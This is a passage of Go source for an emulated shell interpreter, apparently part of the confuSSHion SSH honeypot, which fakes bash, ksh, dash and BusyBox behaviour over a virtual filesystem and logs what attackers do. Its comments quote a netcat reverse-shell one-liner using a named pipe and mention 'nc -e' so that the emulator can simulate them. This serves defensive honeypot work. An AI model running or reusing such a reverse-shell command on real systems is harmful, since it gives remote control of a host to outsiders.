// Package shell interprets bash and ksh93 over a virtual filesystem.
//
// Programs are looked up on PATH in the filesystem. Those with a native
// implementation run it, shell scripts are interpreted, and anything else is
// handed to the Shell's Unknown command. Nothing here touches the host.
package shell

import (
	"bufio"
	"bytes"
	"context"
	"errors"
	"fmt"
	"io"
	"io/fs"
	"log/slog"
	"maps"
	"net/netip"
	"path"
	"slices"
	"strconv"
	"strings"
	"time"

	"github.com/tstromberg/confuSSHion/pkg/vfs"
	"golang.org/x/term"
	"mvdan.cc/sh/v3/syntax"
)

const (
	// maxSteps bounds the simple commands one call to Run may execute, so that
	// an endless loop ends.
	maxSteps = 10000

	// maxDepth bounds nested function, eval, source, and substitution recursion.
	maxDepth = 64

	// maxHistory bounds the interactive history slice length.
	maxHistory = 500

	// maxCaptureBytes bounds per-command captured output passed to OnCommand.
	maxCaptureBytes = 64 << 10

	// maxVarBytes caps a single shell variable's value size against exponential
	// expansion bombs (e.g. x=$x$x in a loop).
	maxVarBytes = 1 << 20
)

// Dialect selects shell-specific behavior such as echo flags, error wording,
// and builtins.
type Dialect int

const (
	// DialectBash matches GNU bash (Linux personas, Solaris root, Haiku).
	DialectBash Dialect = iota
	// DialectKsh matches SysV ksh93 (Solaris /usr/bin/sh, AIX /usr/bin/ksh).
	DialectKsh
	// DialectPOSIX matches BSD /bin/sh and OpenBSD pdksh (FreeBSD, OpenBSD, NetBSD, ULTRIX).
	DialectPOSIX
	// DialectBusyBox matches BusyBox ash (OpenWrt, embedded Linux routers).
	DialectBusyBox
	// DialectDash matches the Debian Almquist shell, /bin/sh on Debian and
	// Ubuntu, which numbers its error messages by input line.
	DialectDash
	// DialectAsh matches the FreeBSD Almquist shell, /bin/sh on FreeBSD and
	// DragonFly, whose builtins report errors without the shell's name.
	DialectAsh
	// DialectCsh matches tcsh, /bin/csh on FreeBSD and DragonFly.
	DialectCsh
)

// A Command is a program. It returns the exit status.
type Command func(ctx context.Context, p *Proc) int

// Proc is one running program.
type Proc struct {
	Sh     *Shell
	Env    map[string]string
	Stdin  io.Reader
	Stdout io.Writer
	Stderr io.Writer
	Path   string   // the program file, with symbolic links resolved
	Args   []string // Args[0] is the name the program was invoked by
	PID    int
}

// Abs returns name relative to the working directory.
func (p *Proc) Abs(name string) string {
	return p.Sh.abs(name)
}

// Printf writes to standard output.
func (p *Proc) Printf(format string, args ...any) {
	printf(p.Stdout, format, args...)
}

// Errorf writes a line to standard error.
func (p *Proc) Errorf(format string, args ...any) {
	printf(p.Stderr, format+"\n", args...)
}

// ShellErrorf reports an error from the shell running p, such as that it
// cannot execute p's program, prefixed as the shell prefixes its errors.
func (p *Proc) ShellErrorf(format string, args ...any) {
	if p.Sh.svr42 {
		// pfmt(3) labels it; only exec failures are worded so yet.
		printf(p.Stderr, "UX:sh: ERROR: "+format+"\n", args...)
		return
	}
	p.Sh.errorf(p.Stderr, format, args...)
}

// Terminal reports whether standard output is the user's terminal.
func (p *Proc) Terminal() bool {
	return p.Sh.TTY != nil && p.Stdout == p.Sh.Stdout
}

// ExecReplaced reports whether a non-interactive shell (-c) exec-optimized
// itself away to run this single simple command directly, as bash does for
// `ssh host 'LC_ALL=C top -bn1'`.
func (p *Proc) ExecReplaced() bool {
	return p.Sh != nil && p.Sh.execReplaced && p.Sh.depth == 0
}

// CommandString returns the raw command string passed to RunCommand, or "" for
// interactive sessions.
func (p *Proc) CommandString() string {
	if p.Sh == nil {
		return ""
	}
	return p.Sh.cmdLine
}

// Subshell returns a new shell process started by the program, reading
// stdin and writing stdout and stderr, as nc -e starts one. Commands run
// in it keep their state, such as the directory, between calls.
func (p *Proc) Subshell(stdin io.Reader, stdout, stderr io.Writer) *Shell {
	c := p.Sh.sub(true)
	c.Stdin, c.Stdout, c.Stderr = stdin, stdout, stderr
	c.interactive = false
	return c
}

// StdoutFIFO reports whether the program writes into a named pipe, as nc
// does in the reverse shell `cat /tmp/f | sh -i 2>&1 | nc HOST PORT >/tmp/f`.
func (p *Proc) StdoutFIFO() bool {
	w, ok := p.Stdout.(*fileWriter)
	if !ok {
		return false
	}
	n, err := p.Sh.FS.Stat(w.path)
	return err == nil && n.Mode&fs.ModeNamedPipe != 0
}

// Netcat runs the shell's Netcat hook, reporting false when there is none
// or it does not simulate this command line.
func (p *Proc) Netcat(ctx context.Context) (int, bool) {
	if p.Sh.Netcat == nil {
		return 0, false
	}
	return p.Sh.Netcat(ctx, p)
}

// Delegate runs the program with the shell's Unknown command.
func (p *Proc) Delegate(ctx context.Context) int {
	return p.Sh.Unknown(ctx, p)
}

// printf writes to w. A write that fails, to a terminal or a pipe, is not
// something a shell reports.
func printf(w io.Writer, format string, args ...any) {
	fmt.Fprintf(w, format, args...) //nolint:errcheck // see above
}

// TTY is the user's interactive terminal. *golang.org/x/term.Terminal
// satisfies this interface directly.
type TTY interface {
	ReadLine() (string, error)
	ReadPassword(prompt string) (string, error)
	SetPrompt(prompt string)
}

// Job is a program started in the background.
type Job struct {
	Start time.Time
	Cmd   string
	PID   int
}

// procs is shared by a shell and every shell it starts.
type procs struct {
	jobs []Job
	next int
}

type savedVar struct {
	val      string
	existed  bool
	exported bool
}

// Shell is one shell process and the state it gives the programs it runs.
type Shell struct {
	FS            *vfs.FS
	Stdin         io.Reader
	Stdout        io.Writer
	Stderr        io.Writer
	TTY           TTY       // nil unless the shell is interactive
	Login         time.Time // when the session began, as utmp records the login
	ttyOut        io.Writer // unwrapped terminal stdout saved by RunInteractive
	ttyErr        io.Writer // unwrapped terminal stderr saved by RunInteractive
	capOut        io.Writer // per-command transcript capture buffer saved by RunInteractive
	rawMux        *rawMux   // single-reader raw/cooked TTY multiplexer for interactive sessions
	win           *winSize  // thread-safe terminal dimensions shared across subshells
	Cmds          map[string]Command
	Unknown       Command // runs programs with no native implementation
	ExecDelay     func(ctx context.Context, resolvedPath string)
	OnUnsupported func(kind, detail string)
	// Netcat, if set, simulates an nc command line, reporting false for
	// one it leaves to the program's own handler.
	Netcat func(ctx context.Context, p *Proc) (int, bool)
	// OpenTCP, if set, connects a bash /dev/tcp/HOST/PORT redirection,
	// reporting why it failed in strerror(3) wording.
	OpenTCP func(ctx context.Context, fsys *vfs.FS, host, port string) (io.ReadWriteCloser, error)
	// Resolve, if set, looks name up in DNS for programs such as getent
	// and ping, returning no addresses for a name that does not resolve.
	Resolve        func(ctx context.Context, name string) []netip.Addr
	sockets        map[int]*socket // descriptors exec opened, closed when the command line ends
	OnCommandStart func(cmd string)
	OnCommand      func(cmd, output string, exitCode int)
	Bash           BashInfo            // the GNU bash build; a known version also enables prompt escape decoding
	promptFn       func(*Shell) string // prompt function saved by RunInteractive for nested bash
	flushCommand   func()              // flushes parent OnCommand before entering a nested interactive shell
	Vars           map[string]string
	Arrays         map[string][]string
	Export         map[string]bool
	Aliases        map[string]string // if non-nil, the shell has alias and unalias
	readonly       map[string]bool   // variables that may not be assigned or unset
	opts           map[string]bool   // set -o options changed from their defaults
	funcs          map[string]*syntax.Stmt
	procs          *procs
	Dir            string
	localScopes    []map[string]savedVar
	Params         []string // $0 and the positional parameters
	aliasing       []string // aliases being expanded
	History        []string
	PathExt        []string // suffixes tried after a program's bare name, as OS/2 kLIBC finds ls.exe for ls
	Dialect        Dialect
	Status         int
	PID            int
	LastBG         int
	Umask          int
	Cols           int // terminal width in columns (0 defaults to 80)
	Rows           int // terminal height in rows (0 defaults to 24)

	// BusyBox is the version of the BusyBox whose ash this is, such as
	// "1.20.2", if known; its wording changed over the years.
	BusyBox string

	zos   bool // z/OS UNIX /bin/sh, whose messages carry their FSUM and EDC IDs
	korn  bool // a Korn shell, with whence and the history alias
	pdksh bool // OpenBSD's ksh, also its sh: the public domain Korn shell
	svr42 bool // UnixWare's SVR4.2 sh, which labels its messages UX:sh
	bsd44 bool // 4.4BSD ash (Rhapsody /bin/sh), whose find_command/exverror omit the shell name

	lineBase int // input lines read before the source now running
	lineno   int // line of the running command, for error messages
	steps    int
	depth    int
	brk      int // enclosing loops still to break out of
	cont     int // enclosing loops still to continue

	interactive  bool   // reading commands from a terminal, so bash omits line numbers
	cmdString    bool   // running a -c command string
	script       bool   // running a script file, which $0 names
	cmdLine      string // raw command string passed to RunCommand
	execReplaced bool   // single simple command under -c; bash exec-replaces itself
	atPrompt     bool   // the interactive shell itself, not a subshell of it
	Exited       bool
	ret          bool
}

// New returns a bash shell with process ID pid, running in dir with env, which
// is exported.
func New(fsys *vfs.FS, pid int, dir string, env map[string]string) *Shell {
	vars := maps.Clone(env)
	if vars == nil {
		vars = make(map[string]string)
	}
	shellName := "bash"
	dialect := DialectBash
	if shPath := vars["SHELL"]; shPath != "" {
		base := path.Base(shPath)
		if base == "nologin" || base == "false" || base == "true" || base == "sync" {
			// System accounts (e.g. daemon, www, nobody) have /usr/sbin/nologin
			// or /bin/false in /etc/passwd; never leak "nologin:" as $0.
			switch {
			case hasBusyBox(fsys):
				shellName = "sh"
				dialect = DialectBusyBox
			case fsys != nil && !hasBash(fsys):
				shellName = "sh"
				dialect = DialectPOSIX
			default:
			}
		} else if base != "" && base != "." && base != "/" {
			shellName = base
			switch {
			case base == "bash":
				dialect = DialectBash
			case base == "csh" || base == "tcsh":
				dialect = DialectCsh
			case base == "ash" || hasBusyBox(fsys):
				dialect = DialectBusyBox
			case base == "dash" || base == "sh" && hasDash(fsys):
				dialect = DialectDash
			case base == "sh" && freeBSDFamily(fsys):
				dialect = DialectAsh
			case strings.HasPrefix(shPath, "/usr/bin/") && (base == "sh" || strings.HasPrefix(base, "ksh")):
				dialect = DialectKsh
			default:
				dialect = DialectPOSIX
			}
		}
	}
	s := &Shell{
		FS:      fsys,
		Dir:     dir,
		Vars:    vars,
		Arrays:  make(map[string][]string),
		Aliases: make(map[string]string), // every Bourne and C shell has alias
		Export:  make(map[string]bool),
		funcs:   make(map[string]*syntax.Stmt),
		procs:   &procs{next: pid + 1},
		win:     &winSize{},
		Params:  []string{shellName},
		Dialect: dialect,
		PID:     pid,
		Umask:   0o022,
		Login:   time.Now().UTC(),

		// Only a z/OS UNIX file system has the TSO bridge /bin/tsocmd, only
		// OpenBSD has rcctl, only UnixWare has a cf.d kernel build tree, and
		// only Rhapsody has /mach_kernel.
		zos:   dialect == DialectPOSIX && hasFile(fsys, "/bin/tsocmd"),
		pdksh: dialect == DialectPOSIX && hasFile(fsys, "/usr/sbin/rcctl"),
		svr42: dialect == DialectPOSIX && hasFile(fsys, "/etc/conf/cf.d"),
		bsd44: dialect == DialectPOSIX && hasFile(fsys, "/mach_kernel"),
	}
	// UNICOS /bin/sh is the Korn shell (SR-2011: "sh (see ksh)").
	s.korn = dialect == DialectKsh || s.zos || dialect == DialectPOSIX && hasFile(fsys, "/etc/udb")
	for k := range env {
		s.Export[k] = true
	}
	if s.Vars["IFS"] == "" {
		s.Vars["IFS"] = " \t\n"
	}
	if s.Vars["PWD"] == "" {
		s.Vars["PWD"] = dir
	}
	return s
}

// SetLoginShell marks s as a login shell (argv[0] prefixed with "-", matching
// login(1) and sshd), so interactive bash and BusyBox ash error messages and
// $0 report "-bash" or "-sh".
func (s *Shell) SetLoginShell() {
	if (s.Dialect == DialectBash || s.Dialect == DialectBusyBox) && len(s.Params) > 0 && s.Params[0] != "" && !strings.HasPrefix(s.Params[0], "-") {
		s.Params[0] = "-" + s.Params[0]
	}
}

// Jobs returns the programs started in the background that have not been
// killed.
func (s *Shell) Jobs() []Job {
	return slices.Clone(s.procs.jobs)
}

// Kill ends the background job pid, reporting whether there was one.
func (s *Shell) Kill(pid int) bool {
	n := len(s.procs.jobs)
	s.procs.jobs = slices.DeleteFunc(s.procs.jobs, func(j Job) bool { return j.PID == pid })
	return len(s.procs.jobs) < n
}

// unsupported records a parsed construct that the evaluator does not handle,
// so real-world attacker usage gaps can be ranked.
func (s *Shell) unsupported(kind, detail string) {
	if s.OnUnsupported != nil {
		s.OnUnsupported(kind, detail)
		return
	}
	slog.Info("unsupported shell construct", "kind", kind, "detail", detail)
}

// abs returns name relative to the working directory.
func (s *Shell) abs(name string) string {
	if path.IsAbs(name) {
		return path.Clean(name)
	}
	return path.Join(s.Dir, name)
}

// fork returns a new process ID.
func (s *Shell) fork() int {
	s.procs.next++
	return s.procs.next - 1
}

// sub returns a child shell. A subshell keeps everything; a new shell
// process keeps only exported variables.
func (s *Shell) sub(process bool) *Shell {
	c := *s
	c.Vars = maps.Clone(s.Vars)
	c.Arrays = make(map[string][]string, len(s.Arrays))
	for k, v := range s.Arrays {
		c.Arrays[k] = slices.Clone(v)
	}
	c.Export = maps.Clone(s.Export)
	c.funcs = maps.Clone(s.funcs)
	c.readonly = maps.Clone(s.readonly)
	c.opts = maps.Clone(s.opts)
	c.Params = slices.Clone(s.Params)
	c.sockets = maps.Clone(s.sockets)
	c.localScopes = nil
	c.steps, c.brk, c.cont, c.ret, c.Exited = 0, 0, 0, false, false
	c.flushCommand = nil
	c.atPrompt = false
	if process {
		if c.Aliases != nil {
			c.Aliases = make(map[string]string)
		}
		maps.DeleteFunc(c.Vars, func(k, _ string) bool { return !s.Export[k] && k != "IFS" })
		clear(c.Arrays)
		clear(c.funcs)
		c.TTY = nil
		c.PID = s.fork()
	}
	return &c
}

// env returns the exported variables.
func (s *Shell) env() map[string]string {
	env := make(map[string]string)
	for k := range s.Export {
		if v, ok := s.Vars[k]; ok {
			env[k] = v
		}
	}
	return env
}

// prefix starts an error message from the shell or, if builtin is set, from
// one of its builtins. Non-interactive bash numbers both by line, but before
// 5.1 a -c string starts at line 0, which only builtin errors still print.
func (s *Shell) prefix(builtin bool) string {
	switch {
	case s.Dialect == DialectKsh && s.TTY != nil:
		return ""
	case s.Dialect == DialectDash:
		return s.Params[0] + ": " + strconv.Itoa(max(s.lineno, 1)) + ": "
	case s.Dialect == DialectAsh && builtin, s.Dialect == DialectCsh, s.bsd44:
		return ""
	case s.Dialect == DialectBash && !s.interactive && (s.lineno > 0 || builtin && s.lineno == 0):
		return s.Params[0] + ": line " + strconv.Itoa(s.lineno) + ": "
	case s.Dialect == DialectBusyBox:
		return s.ashPrefix("")
	case s.pdksh:
		return s.kshPrefix()
	default:
		return s.Params[0] + ": "
	}
}

// ashPrefix starts a BusyBox ash error as ash_vmsg does: with $0, then the
// command running, a builtin or the script, unless that is $0, then, when
// the shell is not interactive, the line. Reading stdin or a -c string, ash
// runs no command of its own, so its errors there carry no line.
func (s *Shell) ashPrefix(command string) string {
	p := s.Params[0] + ": "
	if command == "" && s.script {
		command = s.Params[0]
	}
	if command == "" {
		return p
	}
	if command != s.Params[0] {
		p += command + ": "
	}
	if !s.interactive {
		p += "line " + strconv.Itoa(max(s.lineno, 1)) + ": "
	}
	return p
}

// busyBoxBefore reports whether this is the ash of a BusyBox older than
// major.minor. An unknown BusyBox is taken to be current.
func (s *Shell) busyBoxBefore(major, minor int) bool {
	maj, rest, _ := strings.Cut(s.BusyBox, ".")
	mnr, _, _ := strings.Cut(rest, ".")
	x, err1 := strconv.Atoi(maj)
	y, err2 := strconv.Atoi(mnr)
	return err1 == nil && err2 == nil && (x < major || x == major && y < minor)
}

// kshPrefix starts a pdksh error as error_prefix does: with the shell's name
// and, for input read from a file, its name and line. A script's name is the
// shell's own, so it is given once (/tmp/x[3]: ); stdin is <stdin>, unless
// it is a terminal; a -c string has no name.
func (s *Shell) kshPrefix() string {
	line := "[" + strconv.Itoa(max(s.lineno, 1)) + "]: "
	switch {
	case s.script:
		return s.Params[0] + line
	case s.interactive || s.cmdString || s.TTY != nil:
		return strings.TrimPrefix(s.Params[0], "-") + ": "
	default:
		return strings.TrimPrefix(s.Params[0], "-") + ": <stdin>" + line
	}
}

// errorf reports a shell error.
func (s *Shell) errorf(w io.Writer, format string, args ...any) {
	printf(w, s.prefix(false)+format+"\n", args...)
}

// Incomplete reports whether src ends partway through a command, so that a
// caller reading lines should read another before calling Run.
func Incomplete(src string) bool {
	f, err := parse(src)
	if err != nil {
		return syntax.IsIncomplete(err)
	}
	open := false // a here-document still waiting for its delimiter
	syntax.Walk(f, func(n syntax.Node) bool {
		if r, ok := n.(*syntax.Redirect); ok && (r.Op == syntax.Hdoc || r.Op == syntax.DashHdoc) {
			open = open || !r.ClosePos.IsValid()
		}
		return !open
	})
	return open
}

// Run parses and runs src.
func (s *Shell) Run(ctx context.Context, src string) {
	s.steps = 0
	s.eval(ctx, src, fds{in: s.Stdin, out: s.Stdout, err: s.Stderr})
	s.closeSockets(nil)
}

// closeSockets closes the descriptors exec opened, except those the parent
// shell, whose own they are, passed down in inherited.
func (s *Shell) closeSockets(inherited map[int]*socket) {
	for fd, sk := range s.sockets {
		if inherited[fd] != sk {
			_ = sk.Close() //nolint:errcheck // nothing to report on a simulated socket
		}
	}
	s.sockets = nil
}

// RunStream runs the commands read from r as they arrive, one complete
// command at a time, as a shell reading a pipe or socket does: a server
// driving a reverse shell sees each command's output before it sends the
// next. With prompt set, the shell is interactive and prompts on stderr.
func (s *Shell) RunStream(ctx context.Context, r io.Reader, prompt func(*Shell) string) int {
	br := bufio.NewReaderSize(r, 64<<10)
	var pending strings.Builder
	for !s.Exited && ctx.Err() == nil {
		if prompt != nil && pending.Len() == 0 {
			printf(s.Stderr, "%s", s.expandPrompt(prompt(s)))
		}
		line, err := br.ReadString('\n')
		pending.WriteString(line)
		if err == nil && Incomplete(pending.String()) {
			continue
		}
		if src := pending.String(); strings.TrimSpace(src) != "" {
			// Commands read no further input: it is the shell's script.
			s.eval(ctx, src, fds{in: strings.NewReader(""), out: s.Stdout, err: s.Stderr})
		}
		pending.Reset()
		if err != nil {
			if prompt != nil && s.Dialect == DialectBash {
				printf(s.Stderr, "exit\n")
			}
			break
		}
	}
	return s.Status
}

// RunCommand runs a non-interactive command string (such as `ssh host 'cmd'`)
// and returns its exit status.
func (s *Shell) RunCommand(ctx context.Context, cmd string) int {
	s.TTY = nil
	s.interactive = false
	s.cmdLine = cmd
	s.execReplaced = false
	s.startCmdString()
	if s.OnCommandStart != nil {
		s.OnCommandStart(cmd)
	}
	s.Run(ctx, cmd)
	s.execReplaced = false
	return s.Status
}

// RunInteractive drives an interactive session with VT100 line editing,
// multi-line continuation, and command history, returning the final exit status.
// If s.TTY is nil, a *term.Terminal is created over rw and wired to Stdout/Stderr.
func (s *Shell) RunInteractive(ctx context.Context, rw io.ReadWriter, prompt func(*Shell) string) int {
	if s.TTY == nil {
		mux := newRawMux(rw)
		s.rawMux = mux
		tt := term.NewTerminal(mux, "")
		if cols, rows := s.WindowSize(); cols > 0 && rows > 0 {
			_ = tt.SetSize(cols, rows) //nolint:errcheck // best-effort initial terminal size
		}
		s.TTY = tt
		s.Stdout = tt
		s.Stderr = tt
	}
	s.ttyOut, s.ttyErr = s.Stdout, s.Stderr
	s.promptFn = prompt
	s.interactive, s.atPrompt = true, true
	// Interactive commands reading stdin (e.g. `cat > file`, `wc`, `sha256sum`)
	// must read through s.TTY so Ctrl-C / Ctrl-D return io.EOF instead of
	// blocking forever on raw SSH channel bytes.
	s.Stdin = &ttyStdinReader{tty: s.TTY}
	s.loadHistory()

	ps2 := s.Vars["PS2"]
	if ps2 == "" {
		ps2 = "> "
	}
	var pending strings.Builder
	lines := 0 // input lines read, which dash numbers its errors by
	for !s.Exited && ctx.Err() == nil {
		if pending.Len() == 0 {
			ps1 := "$ "
			if prompt != nil {
				ps1 = prompt(s)
			} else if v := s.Vars["PS1"]; v != "" {
				ps1 = v
			}
			s.TTY.SetPrompt(s.expandPrompt(ps1))
		} else {
			s.TTY.SetPrompt(s.expandPrompt(ps2))
		}

		line, err := s.TTY.ReadLine()
		if err != nil {
			if errors.Is(err, io.EOF) {
				if pending.Len() > 0 {
					s.Run(ctx, pending.String())
				} else if s.Dialect == DialectBash {
					printf(s.Stdout, "%s\n", s.exitWord())
				}
			}
			break
		}
		lines++

		if pending.Len() > 0 {
			pending.WriteByte('\n')
		}
		pending.WriteString(line)
		full := pending.String()
		if Incomplete(full) {
			continue
		}
		pending.Reset()

		trimmed := strings.TrimSpace(full)
		if trimmed == "" {
			continue
		}
		s.recordHistory(trimmed)
		if s.OnCommandStart != nil {
			s.OnCommandStart(trimmed)
		}
		origOut, origErr := s.Stdout, s.Stderr
		var capBuf limitedBuffer
		flushed := false
		if s.OnCommand != nil {
			capBuf.max = maxCaptureBytes
			s.capOut = &capBuf
			s.Stdout = io.MultiWriter(origOut, &capBuf)
			s.Stderr = io.MultiWriter(origErr, &capBuf)
			s.flushCommand = func() {
				if !flushed {
					flushed = true
					s.OnCommand(trimmed, capBuf.String(), 0)
				}
			}
		}
		s.lineBase = lines - strings.Count(full, "\n") - 1
		s.Run(ctx, full)
		s.flushCommand = nil
		s.capOut = nil
		s.Stdout, s.Stderr = origOut, origErr
		if s.OnCommand != nil && !flushed {
			s.OnCommand(trimmed, capBuf.String(), s.Status)
		}
	}
	return s.Status
}

func (s *Shell) loadHistory() {
	if len(s.History) > 0 || s.FS == nil {
		return
	}
	home := s.Vars["HOME"]
	if home == "" {
		return
	}
	quietFS := *s.FS
	quietFS.SkipSampleHooks = true
	data, err := quietFS.ReadFile(path.Join(home, ".bash_history"))
	if err != nil {
		return
	}
	for line := range strings.Lines(string(data)) {
		trimmed := strings.TrimSpace(line)
		if trimmed != "" {
			s.recordHistory(trimmed)
		}
	}
}

func (s *Shell) recordHistory(cmd string) {
	s.History = append(s.History, cmd)
	if len(s.History) > maxHistory {
		s.History = s.History[len(s.History)-maxHistory:]
	}
}

// ttyStdinReader adapts an interactive TTY to io.Reader so foreground commands
// reading stdin terminate cleanly on Ctrl-C / Ctrl-D instead of hanging.
type ttyStdinReader struct {
	tty TTY
	buf []byte
}

func (r *ttyStdinReader) Read(p []byte) (int, error) {
	if len(r.buf) == 0 {
		r.tty.SetPrompt("")
		line, err := r.tty.ReadLine()
		if err != nil {
			return 0, io.EOF
		}
		r.buf = append(r.buf[:0], line...)
		r.buf = append(r.buf, '\n')
	}
	n := copy(p, r.buf)
	r.buf = r.buf[n:]
	return n, nil
}

// eval parses and runs src in this shell.
func (s *Shell) eval(ctx context.Context, src string, f fds) {
	if s.FS != nil {
		prevShellPID := s.FS.ShellPID
		s.FS.ShellPID = s.PID
		defer func() { s.FS.ShellPID = prevShellPID }()
	}
	if s.Dialect == DialectCsh {
		s.evalCsh(ctx, src, f)
		return
	}
	file, err := parse(src)
	if err != nil {
		s.syntaxError(f, src, err)
		return
	}
	prevExec := s.execReplaced
	if s.cmdString && !s.interactive && s.depth == 0 && isSimpleExecStmt(file.Stmts) {
		s.execReplaced = true
	} else {
		s.execReplaced = false
	}
	s.stmts(ctx, file.Stmts, f)
	s.execReplaced = prevExec
}

// isSimpleExecStmt reports whether stmts is a single simple command with no
// redirections or backgrounding, which bash -c runs via direct exec(2) rather
// than forking a child while keeping bash alive.
func isSimpleExecStmt(stmts []*syntax.Stmt) bool {
	if len(stmts) != 1 {
		return false
	}
	st := stmts[0]
	if st.Background || st.Negated || len(st.Redirs) > 0 {
		return false
	}
	call, ok := st.Cmd.(*syntax.CallExpr)
	return ok && len(call.Args) > 0
}

// parse parses src as a bash script (which also covers ksh93 / POSIX syntax).
// Like bash, it reads a "((" that does not form an arithmetic command, as in
// "((X=f; [ -f $X ]) || ((curl ...)))", as two subshells.
func parse(src string) (*syntax.File, error) {
	f, err := parseBash(src)
	retry := src
	for range 8 {
		if err == nil {
			return f, nil
		}
		i := nestedSubshell(retry, err)
		if i < 0 {
			break
		}
		retry = retry[:i+1] + " " + retry[i+1:]
		var rerr error
		if f, rerr = parseBash(retry); rerr == nil {
			return f, nil
		}
		err = rerr
	}
	return parseBash(src) // the error, as the source has it
}

func parseBash(src string) (*syntax.File, error) {
	return syntax.NewParser(syntax.Variant(syntax.LangBash)).Parse(strings.NewReader(src), "")
}

// nestedSubshell returns the offset of the "((" a parse error falls in or
// after, if it opens a command and not a $(( )) expansion, or -1.
func nestedSubshell(src string, err error) int {
	end := len(src)
	if e, ok := errors.AsType[syntax.ParseError](err); ok && !e.Incomplete {
		end = min(int(e.Pos.Offset())+2, len(src))
	}
	for i := strings.LastIndex(src[:end], "(("); i >= 0; i = strings.LastIndex(src[:i], "((") {
		if i == 0 || src[i-1] != '$' {
			return i
		}
	}
	return -1
}

// fds are a command's standard input, output, and error.
type fds struct {
	in       io.Reader
	out, err io.Writer
}

// halted reports whether execution of the current list must stop.
func (s *Shell) halted(ctx context.Context) bool {
	return s.Exited || s.ret || s.brk > 0 || s.cont > 0 || s.steps > maxSteps || ctx.Err() != nil
}

func (s *Shell) stmts(ctx context.Context, list []*syntax.Stmt, f fds) {
	for _, st := range list {
		if s.halted(ctx) {
			return
		}
		s.stmt(ctx, st, f)
	}
}

func (s *Shell) stmt(ctx context.Context, st *syntax.Stmt, f fds) {
	if s.halted(ctx) {
		return
	}
	s.steps++
	s.lineno = s.lineBase + int(st.Pos().Line())
	var bgPID int
	var bgRegistered bool
	if st.Background {
		cmdLine := source(st.Cmd)
		pid := s.fork()
		if cmdName := ExtractCmdName(cmdLine); IsLingeringCommand(cmdName) {
			vp := RegisterProc(s.FS, VirtualProc{
				PPID: 1,
				User: s.FS.User,
				Cmd:  cmdName,
				Args: trailingCommandClause(cmdLine),
			})
			pid = vp.PID
			bgRegistered = true
		}
		bgPID = pid
		// Only an interactive shell announces the job it started.
		switch {
		case !s.atPrompt:
		case s.Dialect == DialectBash || s.Dialect == DialectDash || s.Dialect == DialectAsh:
			printf(f.out, "[%d] %d\n", len(s.procs.jobs)+1, pid)
		default:
			printf(f.out, "%d\n", pid)
		}
		s.LastBG = pid
		s.procs.jobs = append(s.procs.jobs, Job{PID: pid, Cmd: cmdLine, Start: time.Now().UTC()})
		f.in = strings.NewReader("")
	}
	dropBG := func() {
		if !st.Background {
			return
		}
		s.Kill(bgPID)
		if bgRegistered {
			KillProcs(s.FS, func(vp VirtualProc) bool { return vp.PID == bgPID })
		}
	}

	f, op, err := s.redirect(ctx, st.Redirs, f)
	if err != nil {
		dropBG()
		op.closeSockets(nil)
		s.errorf(f.err, "%v", err)
		s.Status = 1
		if s.Dialect == DialectDash || s.Dialect == DialectAsh {
			s.Status = 2
		}
		return
	}
	status := s.cmd(ctx, st.Cmd, f)
	if c, ok := st.Cmd.(*syntax.CallExpr); ok && len(c.Args) == 1 && c.Args[0].Lit() == "exec" {
		// exec without a command opens its redirections in the shell.
		for fd, sk := range op.fds {
			if old := s.sockets[fd]; old != nil && old != sk {
				_ = old.Close() //nolint:errcheck // nothing to report on a simulated socket
			}
			if s.sockets == nil {
				s.sockets = make(map[int]*socket)
			}
			s.sockets[fd] = sk
		}
	}
	op.closeSockets(s.sockets)
	for _, w := range op.files {
		if err := w.close(); err != nil {
			s.errorf(f.err, "%v", s.redirCreateError(w.name, err))
			status = 1
		}
	}
	if st.Background {
		if status != 0 {
			// A background command that failed to exec (missing file, wrong ELF
			// arch, syntax error, etc.) is not running; remove its job and
			// virtual process so ps/pgrep probes see it fail and try fallbacks.
			dropBG()
		}
		status = 0
	}
	if st.Negated {
		if status == 0 {
			status = 1
		} else {
			status = 0
		}
	}
	s.Status = status
}

// source renders a syntax node for display or logging.
func source(node syntax.Node) string {
	if node == nil {
		return ""
	}
	var b strings.Builder
	if err := syntax.NewPrinter(syntax.Minify(true)).Print(&b, node); err != nil {
		return "?"
	}
	return b.String()
}

func (s *Shell) cmd(ctx context.Context, cmd syntax.Command, f fds) int {
	switch c := cmd.(type) {
	case nil:
		return s.Status
	case *syntax.CallExpr:
		return s.call(ctx, c, f)
	case *syntax.DeclClause:
		return s.declClause(ctx, c, f)
	case *syntax.BinaryCmd:
		return s.binary(ctx, c, f)
	case *syntax.Block:
		s.stmts(ctx, c.Stmts, f)
		return s.Status
	case *syntax.Subshell:
		sub := s.sub(false)
		sub.steps = s.steps
		sub.stmts(ctx, c.Stmts, f)
		s.steps = sub.steps
		return sub.Status
	case *syntax.IfClause:
		return s.ifClause(ctx, c, f)
	case *syntax.WhileClause:
		return s.whileClause(ctx, c, f)
	case *syntax.ForClause:
		return s.forClause(ctx, c, f)
	case *syntax.CaseClause:
		return s.caseClause(ctx, c, f)
	case *syntax.FuncDecl:
		if c.Name == nil || c.Body == nil {
			s.unsupported("anon_func", source(c))
			return 2
		}
		s.funcs[c.Name.Value] = c.Body
		return 0
	case *syntax.ArithmCmd:
		val, err := s.arith(ctx, c.X)
		if err != nil {
			s.errorf(f.err, "%v", err)
			return 1
		}
		if val == 0 {
			return 1
		}
		return 0
	case *syntax.TestClause:
		return s.testClause(ctx, c, f)
	case *syntax.TimeClause:
		start := time.Now()
		if c.Stmt != nil {
			s.stmt(ctx, c.Stmt, f)
		}
		elapsed := time.Since(start)
		userDur, sysDur := splitTimeUsage(elapsed)
		if c.PosixFormat {
			printf(f.err, "real %.2f\nuser %.2f\nsys %.2f\n",
				elapsed.Seconds(), userDur.Seconds(), sysDur.Seconds())
		} else {
			printf(f.err, "\nreal\t%s\nuser\t%s\nsys\t%s\n",
				formatBashDuration(elapsed), formatBashDuration(userDur), formatBashDuration(sysDur))
		}
		return s.Status
	default:
		s.unsupported("cmd", fmt.Sprintf("%T: %s", cmd, source(cmd)))
		s.errorf(f.err, "syntax error")
		return 2
	}
}

func (s *Shell) declClause(ctx context.Context, c *syntax.DeclClause, f fds) int {
	if c.Variant == nil {
		return 2
	}
	variant := c.Variant.Value
	markExport := variant == "export"
	unExport := false
	isLocal := variant == "local"
	markRO := variant == "readonly"
	printMode := false
	hasArgs := false
	if isLocal && len(s.localScopes) == 0 {
		return s.localOutsideFunction(f.err)
	}
	// declare applies its arguments one at a time and stops at the first
	// readonly variable it cannot assign.
	apply := func(name, val string, hasVal, appendVal bool) int {
		if s.readonly[name] && (hasVal || isLocal) {
